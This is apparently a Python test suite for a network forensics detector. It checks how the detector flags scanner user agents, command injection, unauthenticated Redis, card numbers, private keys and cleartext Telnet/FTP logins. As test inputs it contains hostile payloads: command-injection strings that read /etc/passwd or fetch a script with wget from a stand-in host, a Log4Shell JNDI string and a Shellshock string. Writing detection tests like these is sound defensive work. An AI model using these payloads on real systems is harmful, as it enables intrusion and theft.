"""
Forensics reading more than is there, and less.
===============================================
A whole-program review found these: findings raised by a word inside another
word or a server's text read as a login, and findings missed because only
the first candidate was looked at. Each is here with what it was.

Addresses are documentation ranges or made up, and every credential is fake.
"""

import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(1, os.path.dirname(os.path.abspath(__file__)))  # tests/, for _test_support

import _test_support  # noqa: E402,F401

from test_third_review import T0, http_get, tcp  # noqa: E402

PC = '192.168.10.32'
NAS = '192.168.10.21'
SITE = '203.0.113.80'


def forensics():
    from src.forensics import NetworkForensics
    return NetworkForensics()


def found(f, data_type):
    return [d for d in f.sensitive_data if d['data_type'] == data_type]


class TestAnAttackToolsNameInsideAnotherWord(unittest.TestCase):
    """The CRITICAL user agents were looked for anywhere in the header, so a
    game launcher was the Empire attack framework and two apps were botnets."""

    def agents(self, *agents):
        f = forensics()
        for i, agent in enumerate(agents):
            f.analyze_packet(tcp(f'192.168.10.{40 + i}', 50000, SITE, 80,
                                 http_get('example.com', '/', agent), server=80, ts=T0 + i))
        return [(d['risk'], d['evidence']['matched'])
                for d in found(f, 'Suspicious User Agent')]

    def test_a_word_that_only_contains_one(self):
        self.assertEqual(self.agents('AgeOfEmpiresLauncher/2.1', 'SatoriReader/4.0 (iPhone)',
                                     'TsunamiAlertWidget/1.3', 'Zenmap-Docs-Viewer/1.0 unmapped',
                                     'Mozilla/5.0 (X11) Remirai/2', 'PowaspClient/1'), [])

    def test_the_tools_themselves_in_the_forms_they_send(self):
        tools = (('sqlmap/1.8#stable (https://sqlmap.org)', 'sqlmap'),
                 ('Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)', 'nikto'),
                 ('Mozilla/5.0 (compatible; Nmap Scripting Engine; '
                  'https://nmap.org/book/nse.html)', 'nmap'),
                 ('masscan/1.3 (https://github.com/robertdavidgraham/masscan)', 'masscan'),
                 ('DirBuster-1.0-RC1 (http://www.owasp.org/index.php/'
                  'Category:OWASP_DirBuster_Project)', 'dirbuster'),
                 ('Mozilla/5.0 [en] (X11, U; OpenVAS-VT 9.0.3)', 'openvas'),
                 ('Wfuzz/3.1.0', 'wfuzz'), ('Arachni/v1.5.1', 'arachni'),
                 ('Vega/1.0', 'vega/'), ('Tsunami/2.0', 'tsunami'), ('ZmEu', 'zmeu'),
                 ('Mozilla/4.0 (compatible; MSIE 6.0) Cobalt Strike', 'cobalt strike'),
                 ('Mozilla/5.0 ${jndi:ldap://203.0.113.9/a}', '${jndi'),
                 ('() { :; }; /bin/true', '() { :'))
        for agent, matched in tools:
            self.assertEqual(self.agents(agent), [('CRITICAL', matched)], agent)

    def test_an_underscore_or_a_dash_ends_a_name(self):
        self.assertEqual(self.agents('acunetix_wvs_security_test', 'x-nessus-scan/1'),
                         [('CRITICAL', 'acunetix'), ('CRITICAL', 'nessus')])


class TestACommandInjectionIsInWhatCarriesOne(unittest.TestCase):
    """";id" and "|cat" were looked for in every header, so a cookie written
    without a space after its semicolon was a CRITICAL command injection."""

    AGENT = 'Mozilla/5.0 (X11; Linux x86_64)'

    def attacks(self, path='/index.html', headers=(), body=b'', method='GET'):
        lines = [f'{method} {path} HTTP/1.1', 'Host: shop.example', f'User-Agent: {self.AGENT}',
                 *headers]
        if body:
            lines.append(f'Content-Length: {len(body)}')
        f = forensics()
        f.analyze_packet(tcp(PC, 50000, SITE, 80,
                             ('\r\n'.join(lines) + '\r\n\r\n').encode() + body, server=80))
        return [d['evidence']['matched'] for d in found(f, 'HTTP Attack Pattern')]

    def test_a_cookie_is_not_a_shell_command(self):
        self.assertEqual(self.attacks(headers=['Cookie: lang=en;id=42']), [])

    def test_nor_are_other_headers(self):
        self.assertEqual(self.attacks(headers=['X-Client: a;sh;b|id', 'Accept: text/x;ls',
                                               'Referer: http://shop.example/list;cat=3']), [])

    def test_in_the_target_it_still_is(self):
        for path in ('/ping?host=127.0.0.1;cat+/etc/passwd', '/cgi-bin/status|id',
                     '/diag.cgi?ip=;wget+http://203.0.113.9/x.sh'):
            self.assertEqual(self.attacks(path), ['Command injection attempt'], path)

    def test_and_in_a_form_posted_to_the_server(self):
        """A form's fields are a query string in the body: how most device exploits
        send theirs."""
        form = ['Content-Type: application/x-www-form-urlencoded']
        self.assertEqual(self.attacks('/apply.cgi', form, method='POST',
                                      body=b'ping_ip=127.0.0.1;wget+http://203.0.113.9/x.sh'),
                         ['Command injection attempt'])
        self.assertEqual(self.attacks('/apply.cgi', form, method='POST',
                                      body=b'ping_ip=192.168.10.1&count=4'), [])

    def test_not_in_a_body_that_is_not_a_form(self):
        """Escaped markup is full of semicolons before short words."""
        soap = (b'<s:Body><u:SetMeta><Meta>&lt;id&gt;7&lt;/id&gt;&quot;cat&quot;&amp;id=4'
                b'</Meta></u:SetMeta></s:Body>')
        self.assertEqual(self.attacks('/upnp/control', ['Content-Type: text/xml; charset=utf-8'],
                                      method='POST', body=soap), [])
        self.assertEqual(self.attacks('/api', ['Content-Type: application/json'], method='POST',
                                      body=b'{"style": "a{b:c;id:d}"}'), [])

    def test_the_other_patterns_still_read_the_headers(self):
        self.assertEqual(self.attacks(headers=['X-Api-Version: ${jndi:ldap://203.0.113.9/a}']),
                         ['Log4Shell (CVE-2021-44228) exploit attempt'])
        self.assertEqual(self.attacks(headers=['Referer: () { :; }; /bin/true']),
                         ['Shellshock (CVE-2014-6271) exploit attempt'])



class TestARedisConnectionOpenBeforeCaptureStarted(unittest.TestCase):
    """A pooled connection authenticated once, before NetSentinel started; its
    commands and their answers were a CRITICAL "Redis No Auth" at every start."""

    GET = b'*2\r\n$3\r\nGET\r\n$3\r\nkey\r\n'

    def open_redis(self, *, syn, client_port=50000, auth=False):
        f = forensics()
        if syn:
            f.analyze_packet(tcp(PC, client_port, NAS, 6379, flags='S', server=6379))
            f.analyze_packet(tcp(NAS, 6379, PC, client_port, flags='SA', server=6379,
                                 ts=T0 + 0.001))
        if auth:
            f.analyze_packet(tcp(PC, client_port, NAS, 6379,
                                 b'*2\r\n$4\r\nAUTH\r\n$8\r\nexample1\r\n', server=6379))
        for i in range(3):
            f.analyze_packet(tcp(PC, client_port, NAS, 6379, self.GET, server=6379,
                                 ts=T0 + 1 + i))
            f.analyze_packet(tcp(NAS, 6379, PC, client_port, b'$5\r\nvalue\r\n', server=6379,
                                 ts=T0 + 1.01 + i))
        return f

    def test_a_connection_whose_start_was_not_seen_is_not_judged(self):
        self.assertEqual(found(self.open_redis(syn=False), 'Redis No Auth'), [])

    def test_one_seen_from_its_start_is(self):
        [item] = found(self.open_redis(syn=True), 'Redis No Auth')
        self.assertEqual((item['source_ip'], item['destination_ip'], item['risk']),
                         (PC, NAS, 'CRITICAL'))

    def test_and_one_that_authenticates_after_its_start_is_not_open(self):
        self.assertEqual(found(self.open_redis(syn=True, auth=True), 'Redis No Auth'), [])

    def test_the_start_of_one_connection_is_not_anothers(self):
        f = forensics()
        f.analyze_packet(tcp(PC, 50001, NAS, 6379, flags='S', server=6379))
        f.analyze_packet(tcp(PC, 50000, NAS, 6379, self.GET, server=6379, ts=T0 + 1))
        f.analyze_packet(tcp(NAS, 6379, PC, 50000, b'$5\r\nvalue\r\n', server=6379,
                             ts=T0 + 1.01))
        self.assertEqual(found(f, 'Redis No Auth'), [])



class TestEveryCardShapedNumberIsChecked(unittest.TestCase):
    """Only the first card-shaped number was Luhn-checked, so an order number
    before the card hid the card. 4111111111111111 is the public test Visa."""

    SHOP = '198.51.100.40'

    def cards(self, body):
        f = forensics()
        f.analyze_packet(tcp(PC, 50413, self.SHOP, 80,
                             http_get('shop.example', '/checkout', method='POST', body=body),
                             server=80))
        return [d['value'] for d in found(f, 'Credit Card')]

    def test_a_card_after_a_number_that_is_not_one(self):
        [detail] = self.cards(b'order=4000000000000001&cardnumber=4111111111111111&cvv=123')
        self.assertTrue(detail.startswith('****1111'), detail)

    def test_numbers_that_are_none_are_still_nothing(self):
        self.assertEqual(self.cards(b'order=4000000000000001&ref=4000000000000003&cvv=123'), [])



class TestEveryKindOfPrivateKey(unittest.TestCase):
    """Only "PRIVATE KEY" and "RSA PRIVATE KEY" were seen: an OpenSSH key, the
    format ssh-keygen writes, went by in the clear unnoticed. Headers only:
    the bodies here are not keys."""

    def keys(self, *headers):
        f = forensics()
        for i, header in enumerate(headers):
            f.analyze_packet(tcp(PC, 50000 + i, NAS, 21,
                                 f'STOR id\r\n-----BEGIN {header}-----\nAAAA\n'.encode(),
                                 server=21, ts=T0 + i))
        return len(found(f, 'Private Key'))

    def test_each_kind(self):
        for header in ('PRIVATE KEY', 'RSA PRIVATE KEY', 'OPENSSH PRIVATE KEY',
                       'EC PRIVATE KEY', 'DSA PRIVATE KEY', 'ENCRYPTED PRIVATE KEY',
                       'PGP PRIVATE KEY BLOCK'):
            self.assertEqual(self.keys(header), 1, header)

    def test_public_halves_are_not(self):
        self.assertEqual(self.keys('PUBLIC KEY', 'CERTIFICATE', 'PGP PUBLIC KEY BLOCK',
                                   'OPENSSH PUBLIC KEY'), 0)



class TestALoginNameIsWhatTheClientSends(unittest.TestCase):
    """A server's text was read as a login: Telnet's "Last login: Mon ..." was a
    CRITICAL username "Mon", FTP's "230 User logged in" the username "logged"."""

    def creds(self, *packets):
        f = forensics()
        for i, (to_server, payload) in enumerate(packets):
            ends = (PC, 50000, NAS, 23) if to_server else (NAS, 23, PC, 50000)
            port = 21 if payload.startswith((b'USER', b'PASS', b'230', b'331')) else 23
            ends = tuple(port if e == 23 else e for e in ends)
            f.analyze_packet(tcp(*ends, payload, server=port, ts=T0 + i))
        return [(c['protocol'], c['credential_type'], c['value']) for c in f.credentials_found]

    def test_what_a_telnet_server_says_after_a_login(self):
        self.assertEqual(self.creds(
            (False, b'Last login: Mon Dec 14 09:12:01 2026 from 192.168.10.32\r\n'),
            (False, b'Welcome. Your username: is shown above; password: change it.\r\n$ ')), [])

    def test_what_an_ftp_server_says(self):
        self.assertEqual(self.creds((False, b'230 User logged in, proceed.\r\n'),
                                    (False, b'331 PASS required for demo\r\n')), [])

    def test_an_ftp_login_is_still_found(self):
        self.assertEqual([c[:2] for c in self.creds((True, b'USER demo\r\n'),
                                                     (True, b'PASS example-only\r\n'))],
                         [('FTP', 'username'), ('FTP', 'password')])

    def test_a_telnet_login_typed_a_key_at_a_time(self):
        """The server prompts; the client's keys, one packet each, are the answer.
        The server echoes the name but not the password."""
        packets = [(False, b'\xff\xfb\x01\xff\xfb\x03\r\nnas login: ')]
        for key in b'demo\r':
            packets += [(True, bytes([key])), (False, bytes([key]))]
        packets += [(False, b'\r\nPassword: ')]
        packets += [(True, bytes([key])) for key in b'example-x\x7fonly\r\x00']
        packets += [(False, b'\r\nLast login: Mon Dec 14 09:12:01 2026\r\n$ '),
                    (True, b'ls -l\r\n')]
        found_ = self.creds(*packets)
        self.assertEqual([c[:2] for c in found_],
                         [('Telnet', 'username'), ('Telnet', 'password')])
        self.assertEqual(found_[0][2], 'demo')
        self.assertNotIn('example-only', found_[1][2])

    def test_and_a_line_at_a_time(self):
        found_ = self.creds((False, b'User Name: '), (True, b'demo\r\n'),
                            (False, b'\r\nPassword:'), (True, b'example-only\r\n'))
        self.assertEqual([c[:2] for c in found_],
                         [('Telnet', 'username'), ('Telnet', 'password')])


if __name__ == '__main__':
    unittest.main()
